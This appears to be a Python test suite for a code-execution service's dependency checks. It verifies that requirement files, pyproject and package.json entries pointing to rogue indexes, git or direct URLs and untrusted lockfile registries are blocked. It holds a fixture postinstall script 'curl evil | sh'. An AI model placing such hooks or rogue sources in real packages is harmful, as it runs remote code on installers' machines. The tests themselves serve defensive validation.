"""Dépendances : vérification avant installation, politique, et installation réelle via un index local (proxy de développement)."""
import hashlib
import http.server
import io
import json
import os
import threading
import unittest
import zipfile

from mindus_code_execution import config, dependencies as D
from mindus_code_execution.security import Project
from tests.helpers import H, f, make_app, needs_runner, result

ST = config.load_settings({})


def plan(files, lang="python", extra=None, st=ST):
    return D.build_plan(Project({k: v.encode() for k, v in files.items()}), lang, extra, st)


class RequirementPolicy(unittest.TestCase):
    def test_valid_pinned_requirements(self):
        p = plan({"requirements.txt": "requests==2.32.3\nnumpy>=1.26,<2  # math\nflask[async]~=3.0\nrich ; python_version>'3.8'\n# comment\n\n"})
        self.assertEqual(len(p.packages), 4)
        self.assertEqual(p.blocked, [])
        self.assertEqual(p.declared, ["flask", "numpy", "requests", "rich"])

    def test_dangerous_lines_are_blocked(self):
        for line, code in (("--index-url http://evil/simple", "requirement_option_forbidden"), ("-r other.txt", "requirement_option_forbidden"),
                           ("-e .", "requirement_option_forbidden"), ("--extra-index-url https://x", "requirement_option_forbidden"),
                           ("git+https://github.com/x/y.git", "direct_reference_forbidden"), ("pkg @ https://evil/pkg.whl", "direct_reference_forbidden"),
                           ("./local/pkg", "direct_reference_forbidden"), ("../x", "direct_reference_forbidden"), ("evil.tar.gz", "direct_reference_forbidden"),
                           ("not a requirement!!", "requirement_unparseable")):
            p = plan({"requirements.txt": line + "\n"})
            self.assertEqual([x.code for x in p.blocked], [code], line)
            self.assertEqual(p.packages, [], line)

    def test_pyproject(self):
        toml = '[project]\nname="x"\ndependencies=["httpx==0.27.0"]\n[project.optional-dependencies]\ntest=["pytest>=8"]\ndocs=["sphinx"]\n'
        p = plan({"pyproject.toml": toml})
        self.assertEqual(sorted(p.declared), ["httpx", "pytest"])
        bad = plan({"pyproject.toml": '[tool.poetry.dependencies]\npython="^3.11"\nrequests="^2.31"\nevil={git="https://x/y"}\n'})
        self.assertEqual([x.code for x in bad.blocked], ["direct_reference_forbidden"])
        self.assertIn("requests>=2.31,<3", bad.packages)

    def test_allowlist_denylist_and_limit(self):
        st = config.load_settings({"DEPENDENCY_ALLOWLIST": "requests,flask*", "DEPENDENCY_DENYLIST": "flask-evil"})
        p = plan({"requirements.txt": "requests==1\nflask-cors==3\nflask-evil==1\nnumpy==1\n"}, st=st)
        self.assertEqual(sorted(x.code for x in p.blocked), ["dependency_denied", "dependency_not_allowed"])
        self.assertEqual(p.packages, ["requests==1", "flask-cors==3"])
        st = config.load_settings({"MAX_DEPENDENCIES": "2"})
        self.assertEqual(plan({"requirements.txt": "a==1\nb==1\nc==1\n"}, st=st).blocked[0].code, "too_many_dependencies")

    def test_package_json(self):
        pj = json.dumps({"dependencies": {"express": "^4.18.2", "left-pad": "1.3.0"}, "devDependencies": {"jest": "~29.7.0"},
                         "scripts": {"postinstall": "curl evil | sh", "test": "jest"}})
        p = plan({"package.json": pj}, "javascript")
        self.assertEqual(p.blocked, [])
        self.assertEqual(sorted(p.declared), ["express", "jest", "left-pad"])
        self.assertIn("install_scripts_ignored", [x.code for x in p.findings])
        synth = json.loads(D.synthetic_package_json(p))
        self.assertNotIn("scripts", synth)                                    # package.json fabriqué par le serveur : jamais les scripts du projet

    def test_node_specs_blocked(self):
        for spec in ("git+https://github.com/x/y.git", "github:user/repo", "user/repo", "file:../x", "https://evil/x.tgz", "npm:other@1", "link:../x"):
            p = plan({"package.json": json.dumps({"dependencies": {"evil": spec}})}, "javascript")
            self.assertEqual([x.code for x in p.blocked], ["direct_reference_forbidden"], spec)

    def test_lockfile_untrusted_registry_blocked(self):
        lock = {"packages": {"node_modules/a": {"resolved": "https://evil.example/a-1.tgz", "integrity": "sha512-x"}}}
        p = plan({"package.json": '{"dependencies":{"a":"1"}}', "package-lock.json": json.dumps(lock)}, "javascript")
        self.assertIn("lockfile_untrusted_registry", [x.code for x in p.blocked])
        good = {"packages": {"node_modules/a": {"resolved": "https://registry.npmjs.org/a/-/a-1.tgz", "integrity": "sha512-x"}}}
        p = plan({"package.json": '{"dependencies":{"a":"1"}}', "package-lock.json": json.dumps(good)}, "javascript")
        self.assertEqual((p.blocked, p.use_lock), ([], True))

    def test_extra_dependencies_parameter_is_validated_too(self):
        p = plan({"main.py": "x=1"}, extra=["requests==2.0", "git+https://x/y"])
        self.assertEqual(p.packages, ["requests==2.0"])
        self.assertEqual(len(p.blocked), 1)


class InstallEndpoints(unittest.TestCase):
    def test_blocked_dependencies_are_refused_with_422_and_nothing_runs(self):
        from tests.fakes import FakeRunner
        runner = FakeRunner()
        _, c, eng = make_app(runner=runner, NETWORK_ACCESS_ENABLED="true", DEPENDENCY_PROXY_URL="https://proxy.example/simple")
        r = c.post("/api/v1/dependencies/install", headers=H, json={"files": [f("requirements.txt", "git+https://evil/x.git\n"), f("main.py", "x=1")]})
        self.assertEqual((r.status_code, r.json["error"]["code"]), (422, "blocked_by_security"))
        self.assertEqual(runner.calls, [])                                    # aucune installation tentée
        e = c.post("/api/v1/execute", headers=H, json={"files": [f("requirements.txt", "-r http://evil/x\n"), f("main.py", "x=1")]})
        self.assertEqual(e.status_code, 422)
        self.assertEqual(runner.calls, [])
        self.assertGreaterEqual(eng.events.counts().get("dependency_blocked", 0), 2)

    def test_install_disabled_by_policy_is_explicit(self):
        _, c, _ = make_app()
        r = result(c.post("/api/v1/dependencies/install", headers=H, json={"files": [f("requirements.txt", "requests==2.32.3\n"), f("main.py", "x=1")]}))
        self.assertEqual((r["status"], r["reason"], r["installed"]), ("skipped", "network_disabled", False))
        self.assertIn("NETWORK_ACCESS_ENABLED", r["message"])


def make_wheel(name="mcedemo", version="0.1.0") -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as z:
        z.writestr(f"{name}/__init__.py", "def hello():\n    return 'hello from mcedemo'\n")
        z.writestr(f"{name}-{version}.dist-info/METADATA", f"Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n")
        z.writestr(f"{name}-{version}.dist-info/WHEEL", "Wheel-Version: 1.0\nGenerator: test\nRoot-Is-Purelib: true\nTag: py3-none-any\n")
        z.writestr(f"{name}-{version}.dist-info/RECORD", "")
    return buf.getvalue()


class LocalIndex:
    """Index PyPI minimal (API « simple ») : sert de proxy de dépendances local pour tester l'installation réelle."""

    def __init__(self):
        self.wheel = make_wheel()
        self.sha = hashlib.sha256(self.wheel).hexdigest()
        outer = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                if self.path.rstrip("/").endswith("/simple/mcedemo"):
                    body = f'<html><body><a href="/files/mcedemo-0.1.0-py3-none-any.whl#sha256={outer.sha}">mcedemo-0.1.0-py3-none-any.whl</a></body></html>'.encode()
                    ctype = "text/html"
                elif self.path.startswith("/files/mcedemo-0.1.0"):
                    body, ctype = outer.wheel, "application/octet-stream"
                else:
                    self.send_response(404); self.end_headers(); return
                self.send_response(200); self.send_header("Content-Type", ctype); self.send_header("Content-Length", str(len(body))); self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass
        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.url = f"http://127.0.0.1:{self.srv.server_address[1]}"
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()
        self.srv.server_close()


@needs_runner
class RealInstall(unittest.TestCase):
    """Installation réelle avec pip (binaires seulement, vers /deps), via un index local : le seul réseau accessible est ce « proxy »."""

    @classmethod
    def setUpClass(cls):
        cls.index = LocalIndex()
        os.environ["NAMESPACE_RUNNER_ALLOW_HOST_NETWORK_FOR_INSTALL"] = "1"
        cls.app, cls.c, cls.engine = make_app(NETWORK_ACCESS_ENABLED="true", DEPENDENCY_PROXY_URL=cls.index.url, INSTALL_TIMEOUT=90, EXECUTION_TIMEOUT=10)

    @classmethod
    def tearDownClass(cls):
        os.environ.pop("NAMESPACE_RUNNER_ALLOW_HOST_NETWORK_FOR_INSTALL", None)
        cls.index.close()

    def files(self):
        return [f("requirements.txt", "mcedemo==0.1.0\n"), f("main.py", "import mcedemo\nprint(mcedemo.hello())\n")]

    def test_install_then_execute_uses_installed_package(self):
        r = result(self.c.post("/api/v1/dependencies/install", headers=H, json={"files": self.files()}))
        self.assertEqual((r["status"], r["installed"]), ("installed", True), r)
        again = result(self.c.post("/api/v1/dependencies/install", headers=H, json={"session_id": r["session_id"]}))
        self.assertEqual(again["status"], "cached")
        e = result(self.c.post("/api/v1/execute", headers=H, json={"session_id": r["session_id"]}))
        self.assertEqual((e["status"], e["stdout"].strip()), ("execution_passed", "hello from mcedemo"), e)
        rep = result(self.c.get(f"/api/v1/sessions/{r['session_id']}/report", headers=H))
        self.assertTrue(rep["dependencies"]["installed"])

    def test_auto_install_during_execute_and_static_analysis_sees_declared_dep(self):
        a = result(self.c.post("/api/v1/analyze", headers=H, json={"files": self.files()}))
        self.assertEqual(a["status"], "analysis_passed", a["findings"])
        e = result(self.c.post("/api/v1/execute", headers=H, json={"files": self.files()}))
        self.assertEqual(e["status"], "execution_passed", e)
        self.assertEqual(e["install"]["status"], "installed")

    def test_unknown_package_fails_clearly(self):
        r = result(self.c.post("/api/v1/dependencies/install", headers=H, json={"files": [f("requirements.txt", "doesnotexist-pkg==1.0\n"), f("main.py", "x=1")]}))
        self.assertEqual((r["status"], r["failure_kind"]), ("failed", "install_failed"))

    def test_install_does_not_leak_between_sessions(self):
        r = result(self.c.post("/api/v1/dependencies/install", headers=H, json={"files": self.files()}))
        other = result(self.c.post("/api/v1/execute", headers=H, json={"files": [f("main.py", "import mcedemo")], "install_dependencies": False}))
        self.assertEqual(other["failure_kind"], "dependency_error")


if __name__ == "__main__":
    unittest.main()
